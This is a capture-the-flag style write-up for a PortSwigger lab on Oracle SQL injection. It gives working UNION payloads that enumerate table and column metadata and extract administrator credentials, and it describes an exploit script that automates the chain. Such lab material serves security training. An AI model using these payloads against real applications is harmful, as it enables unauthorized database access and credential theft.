# SQL injection attack, listing the database contents on Oracle

## Lab Information
- Vulnerability section: SQL injection
- Difficulty: Practitioner
- Lab page: https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle

## 1. Lab Objective
Use the product-category filter to enumerate an Oracle schema, identify the table and columns that store credentials, retrieve the administrator credentials, and authenticate through the normal login function.

## 2. Vulnerability Explanation
The category filter is injectable and the query results are reflected in the response. A UNION query can append rows from Oracle metadata views, but it must return the same number of columns as the original query and must include a FROM clause. Oracle’s DUAL table is suitable for type probes; ALL_TABLES and ALL_TAB_COLUMNS expose the schema information needed by this lab.

## 3. Solution Walkthrough
1. Send a request through the product-category filter and determine the original query shape. The UNION probes used in this lab return two columns, and Oracle requires a valid source table for each SELECT.
2. Confirm the Oracle syntax with a two-column probe such as:

   ```text
   ' UNION SELECT 'a', 'a' FROM DUAL--
   ```

3. Enumerate table names with `ALL_TABLES`:

   ```text
   ' UNION SELECT table_name, NULL FROM all_tables--
   ```

   Inspect the reflected rows and select the table whose name begins with `USERS_`.

4. Enumerate that table’s columns with `ALL_TAB_COLUMNS`, substituting the discovered table name:

   ```text
   ' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name = 'USERS_abcdef'--
   ```

5. Identify the randomized `USERNAME_...` and `PASSWORD_...` columns, then retrieve the credential pairs:

   ```text
   ' UNION SELECT USERNAME_abcdef, PASSWORD_abcdef FROM USERS_abcdef--
   ```

6. Use the administrator row and its password with the application’s normal login form.


## 4. Walkthrough images

![found users table](img/found_users_table.png)
![lab description](img/lab_description.png)
![success](img/success.png)
![username and password columns](img/username_and_password_columns.png)
![username and passwords](img/username_and_passwords.png)

## 5. Python Script
`exploit.py` accepts the lab base URL, enumerates Oracle table and column metadata through the reflected category filter, extracts the administrator credentials, and submits them to the login form. The URL is supplied as the first command-line argument; the script keeps the randomized table and column names dynamic.
